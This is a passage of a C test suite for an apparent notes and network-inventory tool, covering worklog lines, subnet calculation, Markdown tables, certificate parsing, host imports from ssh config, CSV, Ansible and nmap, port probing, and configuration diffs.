    CHECK(!strcmp(t2, "# Day\n\nNotes.\n\n## Log\n- 09:00 a\n- 09:30 b\n"), "added: %s", t2);
    free(t);
    free(t2);
    t = wl_add_line("## Log\n- 1\n\n## Later\ntext\n", "- 2");
    CHECK(!strcmp(t, "## Log\n- 1\n- 2\n\n## Later\ntext\n"), "before the next heading: %s", t);
    free(t);
    t = wl_add_line("```\n## Log\n```\n", "- x");
    CHECK(!strcmp(t, "```\n## Log\n```\n\n## Log\n- x\n"), "a Log in a fence is not one: %s", t);
    free(t);
    t = wl_add_line("# T\n### log\n- a", "- b");
    CHECK(!strcmp(t, "# T\n### log\n- a\n- b\n"), "any level, any case, no last newline: %s", t);
    free(t);
    t = wl_add_line("~~~~\ncode\n```\n", "- a");
    CHECK(!strcmp(t, "~~~~\ncode\n```\n~~~~\n\n## Log\n- a\n"), "an open fence is closed first: %s",
          t);
    free(t);
    t = wl_add_line("", "- a");
    CHECK(!strcmp(t, "## Log\n- a\n"), "an empty note: %s", t);
    free(t);

    Buf b = {0};
    wl_line(&b, 0, 1, 20, "fixed\nit");
    CHECK(strstr(b.s, "(20 min) fixed it") && b.s[0] == '-', "a line: %s", b.s);
    buf_free(&b);

    t = wl_ticket_note("4521", "Printer\nB12", 0);
    CHECK(strstr(t, "ticket: \"4521\"\nstatus: open\nopened: ") && strstr(t, "# 4521: Printer B12\n") &&
          strstr(t, "## Log\n"), "ticket note: %s", t);
    free(t);

    WlEntries e = {0};
    wl_entries("x\n## Log\n- 2026-12-03 09:14 (20 min) one\n- 14:02 two\n* (1 h) three\nplain\n"
               "## Next\n- not\n", &e);
    CHECK(e.len == 3 && !strcmp(e.items[0].when, "2026-12-03 09:14") && e.items[0].minutes == 20 &&
          !strcmp(e.items[0].text, "one") && !strcmp(e.items[1].when, "14:02") &&
          e.items[1].minutes == 0 && !strcmp(e.items[1].text, "two") &&
          e.items[2].minutes == 60 && !strcmp(e.items[2].text, "three"), "entries: %zu", e.len);
    wl_entries_free(&e);

    wl_entries("## Log\n- 2026-12-03\n09:14 x\n- 14:0\n", &e);    /* (a date cut by a line end) */
    CHECK(e.len == 2 && !e.items[0].when[0] && !strcmp(e.items[0].text, "2026-12-03") &&
          !strcmp(e.items[1].text, "14:0"), "lines cut short: %zu", e.len);
    wl_entries_free(&e);

    StrVec bl = {0};
    snip_blanks("Hi {{user}}, {{ user }} {{date}} {{title}} {{time:HH}} {{ticket}} {{}} {{a\nb}}", &bl);
    CHECK(bl.len == 2 && !strcmp(bl.items[0], "user") && !strcmp(bl.items[1], "ticket"),
          "blanks: %zu", bl.len);
    sv_free(&bl);
    Settings set;
    memset(&set, 0, sizeof set);
    snprintf(set.date_format, sizeof set.date_format, "YYYY-MM-DD");
    snprintf(set.time_format, sizeof set.time_format, "HH:mm");
    StrVec names = {0}, values = {0}, missing = {0};
    sv_push(&names, xstrdup("USER"));
    sv_push(&values, xstrdup("jdoe {{date}}"));
    char *f = snip_fill("Hi {{user}} on {{date}} re {{title}}: {{ticket}} {{ticket}}", &names,
                        &values, "Reset", 0, &set, &missing);
    CHECK(!strncmp(f, "Hi jdoe {{date}} on 19", 21) && strstr(f, "re Reset: {{ticket}} {{ticket}}") &&
          missing.len == 1 && !strcmp(missing.items[0], "ticket"), "fill: %s", f);
    free(f);
    sv_free(&names);
    sv_free(&values);
    sv_free(&missing);
}

static void test_certs(void)
{
    long long end;
    char sub[200], iss[200];
    CHECK(inv_cert_parse("notAfter=Mar  5 12:00:00 2027 GMT\nsubject=CN = web01\nissuer=C = US, "
                         "O = Let's Encrypt, CN = R3\n", &end, sub, sizeof sub, iss, sizeof iss) == 0
          && !strcmp(sub, "CN = web01") && strstr(iss, "CN = R3"), "parse");
    char date[16];
    inv_epoch_date(end, date, sizeof date);
    CHECK(!strcmp(date, "2027-03-05") && end == 1804248000LL, "%s %lld", date, end);
    inv_epoch_date(0, date, sizeof date);
    CHECK(!strcmp(date, "1970-01-01"), "%s", date);
    inv_epoch_date(951782400LL, date, sizeof date);       /* 2000-02-29 */
    CHECK(!strcmp(date, "2000-02-29"), "%s", date);
    CHECK(inv_cert_parse("subject=x\n", &end, sub, sizeof sub, iss, sizeof iss) != 0 &&
          inv_cert_parse("notAfter=Foo 5 12:00:00 2027 GMT\n", &end, sub, sizeof sub, iss,
                         sizeof iss) != 0, "no or bad end date");
    char *pem = inv_cert_pem("junk\n-----BEGIN CERTIFICATE-----\nAAA\n-----END CERTIFICATE-----\n"
                             "-----BEGIN CERTIFICATE-----\nBBB\n");
    CHECK(pem && !strcmp(pem, "-----BEGIN CERTIFICATE-----\nAAA\n-----END CERTIFICATE-----\n"),
          "the first PEM");
    free(pem);
    CHECK(!inv_cert_pem("-----BEGIN CERTIFICATE-----\nAAA\n"), "an unfinished PEM");
    CHECK(inv_snapshot_name_ok("disk") && inv_snapshot_name_ok("ios-routes") &&
          !inv_snapshot_name_ok("../x") && !inv_snapshot_name_ok("Disk") &&
          !inv_snapshot_name_ok("") && !inv_snapshot_name_ok("-x"), "snapshot names");
    Buf sc = {0};
    CHECK(!strcmp(inv_snapshot_command("ntp: chronyc sources\n", "ntp", &sc), "chronyc sources") &&
          !strcmp(inv_snapshot_command("", "disk", &sc), "df -hP") &&
          !inv_snapshot_command("", "nope", &sc), "snapshot commands");
    buf_free(&sc);
}

static void test_mdtable(void)
{
    Buf d;
    IdxVec m;
    const char *t = "Text\n\n| Key | Does |\n|---|:-:|\n| `j` | move \\| go |\n| [[A\\|b]] |\n\nEnd";
    mdt_input(t, &d, &m);
    CHECK(mdtable_layout(&d, &m, 40) == 1, "one table");
    CHECK(strstr(d.s, "Text\n\n\x04\xE2\x94\x8C") && strstr(d.s, "\x05\xE2\x94\x82 Key ") &&
          strstr(d.s, "\xE2\x95\x9E") && strstr(d.s, "move | go") && strstr(d.s, "[[A|b]]") &&
          strstr(d.s, "\xE2\x94\x98\n\nEnd") && !strstr(d.s, "|---"), "laid out: %s", d.s);
    CHECK(strstr(d.s, "\xE2\x94\x82   Does    \xE2\x94\x82") != NULL, "centred: %s", d.s);
    CHECK(mdt_sane(&d, &m, 40), "within the width, map in order");
    /* the header row's line maps to where its line starts, and its cells */
    size_t hdr = (size_t)(strstr(t, "| Key") - t);
    int found = 0;
    for (size_t k = 0; k + 1 < m.len; k += 2)
        if (m.items[k] == hdr && d.s[m.items[k + 1]] == MDT_HEAD)
            found = 1;
    CHECK(found, "the header's pair");
    size_t key = (size_t)(strstr(t, "Key") - t);
    found = 0;
    for (size_t k = 0; k + 1 < m.len; k += 2)
        if (m.items[k] == key && !strncmp(d.s + m.items[k + 1], "Key", 3))
            found = 1;
    CHECK(found, "a cell's pair");
    buf_free(&d);
    iv_free(&m);

    /* narrow: cells wrap, rows ruled apart; too narrow: as written */
    t = "| a | b |\n| --- | --- |\n| one two three four | five six seven eight nine |\n| x | y |\n";
    mdt_input(t, &d, &m);
    CHECK(mdtable_layout(&d, &m, 24) == 1 && mdt_sane(&d, &m, 24) &&
          strstr(d.s, "\xE2\x94\x9C") && strstr(d.s, "seven"), "wrapped: %s", d.s);
    buf_free(&d);
    iv_free(&m);
    mdt_input(t, &d, &m);
    CHECK(mdtable_layout(&d, &m, 8) == 1 && !strcmp(d.s, t), "too narrow: as written");
    buf_free(&d);
    iv_free(&m);
    t = "| a | b |\n| --- | --- |\n| supercalifragilistic | x |\n";
    mdt_input(t, &d, &m);
    CHECK(mdtable_layout(&d, &m, 18) == 1 && mdt_sane(&d, &m, 18) && strstr(d.s, "supercal"),
          "a long word broken: %s", d.s);
    buf_free(&d);
    iv_free(&m);

    /* not tables */
    const char *nots[] = {
        "```\n| a | b |\n|---|---|\n```\n",            /* in a fence */
        "| a | b |\n|---|\n",                         /* the delimiter's count differs */
        "| a | b |\n| x | y |\n",                     /* no delimiter row */
        "    | a | b |\n    |---|---|\n",             /* indented: code */
        "a \\| b\n---\n",                             /* an escaped pipe, a rule */
        "|\n|\n",
    };
    for (size_t i = 0; i < sizeof nots / sizeof nots[0]; i++) {
        mdt_input(nots[i], &d, &m);
        CHECK(mdtable_layout(&d, &m, 60) == 0 && !strcmp(d.s, nots[i]), "not a table: %s",
              nots[i]);
        buf_free(&d);
        iv_free(&m);
    }
    /* no outer pipes; right-aligned; a table at the very end, no \n */
    t = "Right | b\n--: | ---\n1 | 2";
    mdt_input(t, &d, &m);
    CHECK(mdtable_layout(&d, &m, 60) == 1 && strstr(d.s, "\xE2\x94\x82     1 \xE2\x94\x82") &&
          d.s[d.len - 1] != '\n', "no outer pipes: %s", d.s);
    buf_free(&d);
    iv_free(&m);
    /* wide characters count as 2 */
    if (setlocale(LC_CTYPE, "C.UTF-8") || setlocale(LC_CTYPE, "en_US.UTF-8"))
        CHECK(mdt_cells("\xE6\x97\xA5\xE6\x9C\xAC", 6) == 4 && mdt_cells("ab", 2) == 2, "cells");
    setlocale(LC_CTYPE, "C");
}

static void test_netcalc(void)
{
    NetRange r;
    char err[300], a[64];
    CHECK(net_parse("10.20.1.5/22", NULL, &r, err, sizeof err) == 0 && !r.v6 && r.prefix == 22,
          "v4 with prefix");
    net_addr_str(0, r.net, a, sizeof a);
    CHECK(!strcmp(a, "10.20.0.0"), "network %s", a);
    net_addr_str(0, r.last, a, sizeof a);
    CHECK(!strcmp(a, "10.20.3.255"), "last %s", a);
    CHECK(!strcmp(net_kind(&r), "private (RFC 1918)"), "kind %s", net_kind(&r));
    CHECK(net_parse("10.20.1.5", "255.255.252.0", &r, err, sizeof err) == 0 && r.prefix == 22,
          "netmask word");
    CHECK(net_parse("10.20.1.5/255.255.255.128", NULL, &r, err, sizeof err) == 0 &&
          r.prefix == 25, "netmask after /");
    CHECK(net_parse("10.0.0.1/255.0.255.0", NULL, &r, err, sizeof err) != 0 &&
          strstr(err, "not a netmask"), "a broken mask: %s", err);
    CHECK(net_parse("10.0.0.1/33", NULL, &r, err, sizeof err) != 0, "/33");
    CHECK(net_parse("10.0.0.1/2x", NULL, &r, err, sizeof err) != 0, "/2x");
    CHECK(net_parse("10.0.0.1/-1", NULL, &r, err, sizeof err) != 0, "/-1");
    CHECK(net_parse("10.0.0.1/", NULL, &r, err, sizeof err) != 0, "a bare /");
    CHECK(net_parse("10.0.0/8", NULL, &r, err, sizeof err) != 0, "three octets");
    CHECK(net_parse("", NULL, &r, err, sizeof err) != 0, "nothing");
    CHECK(net_parse("1.2.3.4/8", "255.0.0.0", &r, err, sizeof err) != 0, "both");
    CHECK(net_parse("  8.8.8.8 ", NULL, &r, err, sizeof err) == 0 && r.prefix == 32 &&
          !strcmp(net_kind(&r), "public"), "bare, spaces");
    CHECK(net_parse("0.0.0.0/0", NULL, &r, err, sizeof err) == 0 && r.last[0] == 255 &&
          r.last[3] == 255 && r.net[0] == 0, "/0");
    int p;
    CHECK(net_is_mask("255.255.255.0", &p) && p == 24 && net_is_mask("0.0.0.0", &p) && p == 0 &&
          net_is_mask("255.255.255.255", &p) && p == 32 && !net_is_mask("255.0.255.0", &p) &&
          !net_is_mask("0.0.0.255", &p) && !net_is_mask("x", &p), "netmasks");

    struct { const char *in, *kind; } K[] = {
        { "172.31.0.1", "private (RFC 1918)" }, { "172.32.0.1", "public" },
        { "100.127.0.1", "carrier-grade NAT (RFC 6598)" }, { "127.0.0.1", "loopback" },
        { "169.254.3.4", "link-local (APIPA)" }, { "203.0.113.9", "documentation (RFC 5737)" },
        { "239.1.1.1", "multicast" }, { "250.0.0.1", "reserved" },
        { "255.255.255.255", "broadcast" }, { "10.0.0.0/7", "mixed (a range this wide spans several kinds)" },
        { "::1", "loopback" }, { "::", "unspecified (::)" }, { "fe80::1%eth0", "link-local" },
        { "fd12::1", "unique local (ULA, RFC 4193)" }, { "ff02::1", "multicast" },
        { "2001:db8::1", "documentation (RFC 3849)" }, { "2606:4700::1", "global unicast" },
        { "::ffff:10.0.0.1", "IPv4-mapped" }, { "4000::1", "reserved" },
    };
    for (size_t i = 0; i < sizeof K / sizeof K[0]; i++)
        CHECK(net_parse(K[i].in, NULL, &r, err, sizeof err) == 0 &&
              !strcmp(net_kind(&r), K[i].kind), "kind of %s: %s", K[i].in, net_kind(&r));

    Buf b = {0};
    net_parse("192.168.1.77/26", NULL, &r, err, sizeof err);
    net_report(&r, &b);
    CHECK(strstr(b.s, "address     192.168.1.77") && strstr(b.s, "network     192.168.1.64/26") &&
          strstr(b.s, "netmask     255.255.255.192") && strstr(b.s, "wildcard    0.0.0.63") &&
          strstr(b.s, "broadcast   192.168.1.127") &&
          strstr(b.s, "hosts       192.168.1.65 - 192.168.1.126") &&
          strstr(b.s, "usable      62 (of 64 addresses)"), "report: %s", b.s);
    buf_free(&b);
    net_parse("10.0.0.6/31", NULL, &r, err, sizeof err);
    net_report(&r, &b);
    CHECK(strstr(b.s, "10.0.0.6 - 10.0.0.7") && strstr(b.s, "RFC 3021") && !strstr(b.s, "broadcast   "),
          "/31: %s", b.s);
    buf_free(&b);
    net_parse("2001:db8:abcd:12::5/56", NULL, &r, err, sizeof err);
    net_report(&r, &b);
    CHECK(strstr(b.s, "network     2001:db8:abcd::/56") &&
          strstr(b.s, "last        2001:db8:abcd:ff:ffff:ffff:ffff:ffff") &&
          strstr(b.s, "2^72 (256 /64 networks)"), "v6 report: %s", b.s);
    buf_free(&b);
    net_parse("10.1.2.3/30", NULL, &r, err, sizeof err);
    net_report_json(&r, &b);
    JsonValue j;
    CHECK(json_parse(b.s, &j) == 0, "json parses: %s", b.s);
    const JsonValue *f = json_object_get(&j, "first");
    CHECK(f && f->type == JSON_STRING && !strcmp(f->str, "10.1.2.1"), "json first");
    json_value_free(&j);
    buf_free(&b);
    net_parse("10.0.0.0/31", NULL, &r, err, sizeof err);
    net_report_json(&r, &b);
    CHECK(json_parse(b.s, &j) == 0 && strstr(b.s, "\"broadcast\": null") &&
          strstr(b.s, "\"first\": \"10.0.0.0\"") && strstr(b.s, "\"usable\": \"2\""),
          "/31 json: %s", b.s);
    json_value_free(&j);
    buf_free(&b);

    StrVec v = {0};
    size_t total;
    net_parse("10.0.0.0/22", NULL, &r, err, sizeof err);
    CHECK(net_split(&r, 24, 100, &v, &total, err, sizeof err) == 0 && total == 4 && v.len == 4 &&
          !strcmp(v.items[3], "10.0.3.0/24"), "split /24");
    sv_free(&v);
    CHECK(net_split(&r, 22, 100, &v, &total, err, sizeof err) != 0 &&
          net_split(&r, 33, 100, &v, &total, err, sizeof err) != 0, "split bounds");
    net_parse("10.255.255.0/24", NULL, &r, err, sizeof err);
    CHECK(net_split(&r, 26, 100, &v, &total, err, sizeof err) == 0 && v.len == 4 &&
          !strcmp(v.items[3], "10.255.255.192/26"), "split carries");
    sv_free(&v);
    net_parse("255.255.255.252/30", NULL, &r, err, sizeof err);
    CHECK(net_split(&r, 32, 100, &v, &total, err, sizeof err) == 0 && v.len == 4 &&
          !strcmp(v.items[3], "255.255.255.255/32"), "split to the top");
    sv_free(&v);
    net_parse("2001:db8:0:ff00::/56", NULL, &r, err, sizeof err);
    CHECK(net_split(&r, 64, 1000, &v, &total, err, sizeof err) == 0 && total == 256 &&
          !strcmp(v.items[255], "2001:db8:0:ffff::/64"), "v6 split: %s", v.len ? v.items[v.len - 1] : "");
    sv_free(&v);
    net_parse("::/0", NULL, &r, err, sizeof err);
    CHECK(net_split(&r, 128, 3, &v, &total, err, sizeof err) == 0 && v.len == 3 &&
          total == SIZE_MAX && !strcmp(v.items[2], "::2/128"), "a huge split: the first few");
    sv_free(&v);
}

static void test_inventory(void)
{
    ImportSet s = {0};
    CHECK(inv_import_kind("csv") == IMPORT_CSV && inv_import_kind("nope") < 0, "import kinds");

    /* ssh config */
    inv_import(IMPORT_SSH_CONFIG,
               "Host web01 web02\n  HostName 10.0.0.5\n  User admin\n  Port 2222\n"
               "Host *.lan !x\n  User nobody\nHost db\n  ProxyJump bastion\n  ForwardX11 yes\n"
               "  IdentityFile \"~/.ssh/my key\"\nInclude conf.d/*\nMatch all\n  User z\n"
               "Host bad/name\n", &s);
    CHECK(s.len == 3 && !strcmp(ikv(ih(&s, "web02"), "host"), "10.0.0.5") &&
          !strcmp(ikv(ih(&s, "web01"), "user"), "admin") &&
          !strcmp(ikv(ih(&s, "web01"), "port"), "2222"),
          "ssh config: two names share a block (%zu)", s.len);
    CHECK(!strcmp(ikv(ih(&s, "db"), "jump"), "bastion") && !strcmp(ikv(ih(&s, "db"), "x11"), "yes")
          && !strcmp(ikv(ih(&s, "db"), "identity"), "~/.ssh/my key") &&
          !strcmp(ikv(ih(&s, "db"), "user"), ""), "ssh config: jump, x11, quoted key; Match ignored");
    CHECK(s.problems.len == 2, "ssh config: Include and a bad name reported (%zu)", s.problems.len);
    inv_import_free(&s);

    /* CSV: a byte order mark, quotes, a nameless row, US dates, ; */
    inv_import(IMPORT_CSV,
               "\xEF\xBB\xBF" "Device Name,IP Address,Model,Location,Warranty End,Tags,Protocol,Rack U\n"
               "core1,10.1.0.1,\"C9300, 48p\",\"HQ \"\"main\"\"\",05/01/2027,core net,ssh,12\n"
               ",10.9.9.9,,,,,,\n"
               "\n"
               "pr1,,HP,,2027-02-30x,,rlogin,\n", &s);
    const ImportHost *c1 = ih(&s, "core1");
    CHECK(c1 && !strcmp(ikv(c1, "host"), "10.1.0.1") && !strcmp(ikv(c1, "model"), "C9300, 48p") &&
          !strcmp(ikv(c1, "site"), "HQ \"main\"") && !strcmp(ikv(c1, "warranty"), "2027-05-01") &&
          !strcmp(ikv(c1, "rack_u"), "12") && c1->tags.len == 2, "csv: roles, quotes, dates, tags");
    CHECK(ih(&s, "10.9.9.9") && !strcmp(ikv(ih(&s, "10.9.9.9"), "host"), "10.9.9.9"),
          "csv: no name, the address is the name");
    CHECK(ih(&s, "pr1") && !strcmp(ikv(ih(&s, "pr1"), "host"), "pr1") &&
          !strcmp(ikv(ih(&s, "pr1"), "protocol"), "") &&
          !strcmp(ikv(ih(&s, "pr1"), "warranty"), "2027-02-30x"),
          "csv: no address, the name; a bad protocol left out; an odd date kept as written");
    CHECK(s.problems.len == 1, "csv: the bad protocol reported (%zu)", s.problems.len);
    inv_import_free(&s);
    inv_import(IMPORT_CSV, "name;host\nr1;10.0.0.1\n", &s);
    CHECK(s.len == 1 && !strcmp(ikv(ih(&s, "r1"), "host"), "10.0.0.1"), "csv: ; between fields");
    inv_import_free(&s);
    CHECK(inv_import(IMPORT_CSV, "model,serial\nx,y\n", &s) == -1, "csv: no name column: refused");
    inv_import_free(&s);

    /* Ansible INI */
    inv_import(IMPORT_ANSIBLE,
               "solo\n[web]\nweb[01:03] ansible_user=deploy\nlb ansible_host=10.2.0.10 "
               "role=\"front door\"\n[routers]\nr1 ansible_host=10.0.0.1 "
               "ansible_network_os=cisco.ios.ios\n[web:vars]\nhttp_port=80\n[x:children]\nweb\n", &s);
    CHECK(s.len == 6 && ih(&s, "web02") && !strcmp(ikv(ih(&s, "web03"), "user"), "deploy") &&
          ih(&s, "web03")->tags.len == 1, "ansible: ranges and groups as tags (%zu)", s.len);
    CHECK(!strcmp(ikv(ih(&s, "lb"), "role"), "front door") &&
          !strcmp(ikv(ih(&s, "r1"), "backup"), "ios") && !ih(&s, "http_port"),
          "ansible: quoted values, network os as backup profile, :vars skipped");
    inv_import_free(&s);
    CHECK(inv_import(IMPORT_ANSIBLE, "all:\n  hosts:\n", &s) == -1, "ansible: YAML refused");
    inv_import_free(&s);

    /* nmap */
    inv_import(IMPORT_NMAP,
               "<nmaprun><host><status state=\"up\"/><address addr=\"10.3.0.5\" addrtype=\"ipv4\"/>"
               "<address addr=\"AA:BB\" addrtype=\"mac\" vendor=\"Dell &amp; Co\"/>"
               "<hostnames><hostname name=\"nas.lan\"/></hostnames><ports>"
               "<port protocol=\"tcp\" portid=\"3389\"><state state=\"open\"/></port>"
               "<port protocol=\"tcp\" portid=\"22\"><state state=\"open\"/></port>"
               "<port protocol=\"tcp\" portid=\"80\"><state state=\"closed\"/></port></ports></host>"
               "<host><status state=\"down\"/><address addr=\"10.3.0.6\" addrtype=\"ipv4\"/></host>"
               "<host><status state=\"up\"/><address addr=\"10.3.0.7\" addrtype=\"ipv4\"/><ports>"
               "<port protocol=\"tcp\" portid=\"5901\"><state state=\"open\"/></port></ports></host>"
               "</nmaprun>", &s);
    CHECK(s.len == 2 && !strcmp(ikv(ih(&s, "nas"), "host"), "10.3.0.5") &&
          !strcmp(ikv(ih(&s, "nas"), "protocol"), "") &&
          !strcmp(ikv(ih(&s, "nas"), "vendor"), "Dell & Co") &&
          !strcmp(ikv(ih(&s, "nas"), "open_ports"), "3389, 22"),
          "nmap: up hosts, ssh over rdp, entities (%zu)", s.len);
    CHECK(!strcmp(ikv(ih(&s, "10.3.0.7"), "protocol"), "vnc") &&
          !strcmp(ikv(ih(&s, "10.3.0.7"), "port"), "5901"), "nmap: vnc on 5901");
    inv_import_free(&s);
    CHECK(inv_import(IMPORT_NMAP, "<xml/>", &s) == -1, "nmap: not nmap refused");
    inv_import_free(&s);

    /* names and the note */
    CHECK(inv_name_ok("web-01.lan") && !inv_name_ok(".x") && !inv_name_ok("-x") &&
          !inv_name_ok("a/b") && !inv_name_ok(""), "names");
    CHECK(inv_folder_ok("site1/core") && inv_folder_ok("") && !inv_folder_ok("../x") &&
          !inv_folder_ok("a//b") && !inv_folder_ok("/a"), "folders");
    ImportHost h;
    memset(&h, 0, sizeof h);
    snprintf(h.name, sizeof h.name, "sw1");
    const char *kv[][2] = { { "site", "HQ: rack 4" }, { "host", "10.0.0.1" },
                            { "warranty", "2027-05-01" }, { "notes", "#1 \"best\"" },
                            { "x11", "yes" } };
    for (size_t i = 0; i < 5; i++) {
        sv_push(&h.keys, xstrdup(kv[i][0]));
        sv_push(&h.vals, xstrdup(kv[i][1]));
    }
    sv_push(&h.tags, xstrdup("core"));
    char *t = inv_note_text(&h);
    CHECK(strstr(t, "---\nhost: 10.0.0.1\nx11: yes\nsite: \"HQ: rack 4\"\nwarranty: 2027-05-01\n"
                    "notes: \"#1 \\\"best\\\"\"\ntags: [core]\n---\n# sw1\n") != NULL,
          "note: ordered, quoted where YAML needs it: %s", t);
    CHECK(strstr(t, "- [ ] Renew or replace sw1: its warranty ends 2027-05-01 "
                    "\xF0\x9F\x93\x85 2027-04-01") != NULL, "note: a task 30 days before");
    free(t);
    int added = 0;
    t = inv_note_merge("---\nhost: other\n---\n# sw1\nmine\n", &h, &added);
    CHECK(added == 4 && strstr(t, "host: other\n") && !strstr(t, "10.0.0.1") &&
          strstr(t, "site: \"HQ: rack 4\"\n") && strstr(t, "# sw1\nmine\n"),
          "merge: only what is missing (%d): %s", added, t);
    free(t);
    t = inv_note_merge("# bare\n", &h, &added);
    CHECK(!strncmp(t, "---\nhost: 10.0.0.1\n", 19) && strstr(t, "---\n# bare\n"), "merge: no frontmatter");
    free(t);
    sv_free(&h.keys);
    sv_free(&h.vals);
    sv_free(&h.tags);

    /* choosing hosts */
    char dir[] = "/tmp/cnotes-inv-XXXXXX";
    if (mkdtemp(dir)) {
        char p[300];
        const char *files[][2] = {
            { "hosts/lab/r1.md", "---\nhost: 10.0.0.1\ntags: [core]\n---\n" },
            { "hosts/lab/deep/r2.md", "---\nhost: 10.0.0.2\n---\n" },
            { "hosts/web01.md", "---\nhost: web01\n---\n" },
            { "hosts/notes.md", "no host here\n" },
            { "other/r9.md", "---\nhost: x\n---\n" },
        };
        for (size_t i = 0; i < 5; i++) {
            snprintf(p, sizeof p, "%s/%s", dir, files[i][0]);
            cn_mkdir_parents(p);
            FILE *f = fopen(p, "w");
            if (f) {
                fputs(files[i][1], f);
                fclose(f);
            }
        }
        Vault v;
        vault_load(&v, dir);
        IdxVec got = {0};
        StrVec none = {0};
        char *sel1[] = { "all" };
        inv_select(&v, "hosts", sel1, 1, &got, &none);
        CHECK(got.len == 3, "select all: the host notes in the hosts folder (%zu)", got.len);
        got.len = 0;
        char *sel2[] = { "lab/", "#core", "web01", "nothing" };
        inv_select(&v, "hosts", sel2, 4, &got, &none);
        CHECK(got.len == 3 && none.len == 1 && !strcmp(none.items[0], "nothing"),
              "select: folder (and below), tag, name; the unmatched named (%zu)", got.len);
        got.len = 0;
        char *sel3[] = { "lab/deep/r2" };
        inv_select(&v, "hosts", sel3, 1, &got, &none);
        CHECK(got.len == 1 && !strcmp(v.notes[got.items[0]].title, "r2"), "select: by path");
        iv_free(&got);
        sv_free(&none);

        /* backups: listed in order, other files left out */
        char bd[700];
        inv_backup_dir("hosts", "lab/r1", bd, sizeof bd);
        CHECK(!strcmp(bd, "hosts/configs/lab/r1"), "backup folder: %s", bd);
        const char *bk[] = { "2026-12-03_101500.txt", "2026-11-01_090000.txt", "notes.txt",
                             "2026-12-03_101500.txt.tmp" };
        for (size_t i = 0; i < 4; i++) {
            snprintf(p, sizeof p, "%.40s/%.200s/%.40s", dir, bd, bk[i]);
            cn_mkdir_parents(p);
            FILE *f = fopen(p, "w");
            if (f)
                fclose(f);
        }
        StrVec b = {0};
        inv_backups(dir, "hosts", "lab/r1", &b);
        CHECK(b.len == 2 && strstr(b.items[0], "2026-11-01") && strstr(b.items[1], "2026-12-03"),
              "backups: dated files, oldest first (%zu)", b.len);
        sv_free(&b);
        vault_free(&v);
        char cmd[400];
        snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir);
        CHECK(system(cmd) == 0, "clean up");
    }

    /* status: a port that listens, one that does not, a name that is not. The closed
     * one is a free port this test found by binding to it and letting it go: the
     * kernel refuses it everywhere (port 1 can be filtered instead, by a firewall or
     * WSL, and macOS drops a connection to a port bound but not listening) */
    int ls = socket(AF_INET, SOCK_STREAM, 0), cs = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa, ca;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    ca = sa;
    socklen_t sl = sizeof sa, cl = sizeof ca;
    if (ls >= 0 && cs >= 0 && bind(ls, (struct sockaddr *)&sa, sizeof sa) == 0 && listen(ls, 4) == 0 &&
        getsockname(ls, (struct sockaddr *)&sa, &sl) == 0 && bind(cs, (struct sockaddr *)&ca, sizeof ca) == 0 &&
        getsockname(cs, (struct sockaddr *)&ca, &cl) == 0) {
        close(cs);
        cs = -1;
        Probe pr[4];
        memset(pr, 0, sizeof pr);
        snprintf(pr[0].host, sizeof pr[0].host, "127.0.0.1");
        pr[0].port = ntohs(sa.sin_port);
        snprintf(pr[1].host, sizeof pr[1].host, "127.0.0.1");
        pr[1].port = ntohs(ca.sin_port);
        snprintf(pr[2].host, sizeof pr[2].host, "no-such-host.invalid");
        pr[2].port = 22;
        pr[3].port = 0;                     /* a serial console */
        inv_probe(pr, 4, 2000);
        CHECK(pr[0].state == PROBE_UP, "probe: listening is up (%d)", pr[0].state);
        CHECK(pr[1].state == PROBE_CLOSED, "probe: refused is closed (%d: %s)", pr[1].state,
              pr[1].why);
        CHECK(pr[2].state == PROBE_NONAME, "probe: no such name (%d)", pr[2].state);
        CHECK(pr[3].state == PROBE_LOCAL && !strcmp(inv_probe_word(PROBE_LOCAL), "local"),
              "probe: a serial console is not checked");
    }
    if (ls >= 0)
        close(ls);
    if (cs >= 0)
        close(cs);
    StrVec sn = {0}, st = {0};
    inv_seen_set(&sn, &st, "r1", 100);
    inv_seen_set(&sn, &st, "r2", 200);
    inv_seen_set(&sn, &st, "r1", 300);
    CHECK(sn.len == 2 && inv_seen_get(&sn, &st, "r1") == 300 && inv_seen_get(&sn, &st, "x") == 0,
          "seen: set and get");
    sv_free(&sn);
    sv_free(&st);

    /* profiles */
    Buf sc = {0};
    const char *pc = inv_profile_command("ios: show run brief\nlinux: cat /etc/hosts\n", "IOS", &sc);
    CHECK(pc && !strcmp(pc, "show run brief"), "profile: the setting first");
    pc = inv_profile_command("", "junos", &sc);
    CHECK(pc && !strcmp(pc, "show configuration | display set"), "profile: built in");
    CHECK(!inv_profile_command("", "nope", &sc) && !inv_profile_command("", "", &sc),
          "profile: unknown");
    buf_free(&sc);

    /* cleaning a configuration */
    t = inv_backup_clean("\r\nBuilding configuration...\r\n\r\nCurrent configuration : 1234 bytes\r\n"
                         "!\r\n! Last configuration change at 10:00 by admin\r\nhostname r1   \r\n"
                         "ntp clock-period 36\r\nend\r\n\r\nr1#");
    CHECK(str_is(t, "!\nhostname r1\nend\n"), "clean: volatile lines, CR, spaces, the prompt");
    t = inv_backup_clean("# 2026-12-03 10:00:00 by RouterOS 7.16\n/ip address\nadd x\n[admin@mt] >");
    CHECK(str_is(t, "/ip address\nadd x\n[admin@mt] >\n"), "clean: mikrotik stamp (a prompt "
          "with a space kept)");

    /* diff */
    int ad, rm;
    t = inv_diff("a\nb\nc\n", "a\nb\nc\n", "x", "y", 3, &ad, &rm);
    CHECK(str_is(t, "") && ad == 0 && rm == 0, "diff: the same");
    t = inv_diff("a\nb\nc\nd\ne\nf\ng\nh\ni\nj\n", "a\nb\nc\nd\nE\nf\ng\nh\ni\nj\nk\n", "old",
                 "new", 1, &ad, &rm);
    CHECK(str_is(t, "--- old\n+++ new\n@@ -4,3 +4,3 @@\n d\n-e\n+E\n f\n@@ -10,1 +10,2 @@\n j\n+k\n")
          && ad == 2 && rm == 1, "diff: two hunks, counts");
    t = inv_diff("", "x\ny\n", "o", "n", 3, &ad, &rm);
    CHECK(str_is(t, "--- o\n+++ n\n@@ -0,0 +1,2 @@\n+x\n+y\n") && ad == 2, "diff: from nothing");
    t = inv_diff("a\nb\nc\nd\n", "a\nc\nd\nb\n", "o", "n", 3, &ad, &rm);
    CHECK(ad == 1 && rm == 1, "diff: a moved line is one out, one in (%d, %d)", ad, rm);
    free(t);
    Buf big1 = {0}, big2 = {0};
    for (int i = 0; i < 3000; i++) {
        char l[32];
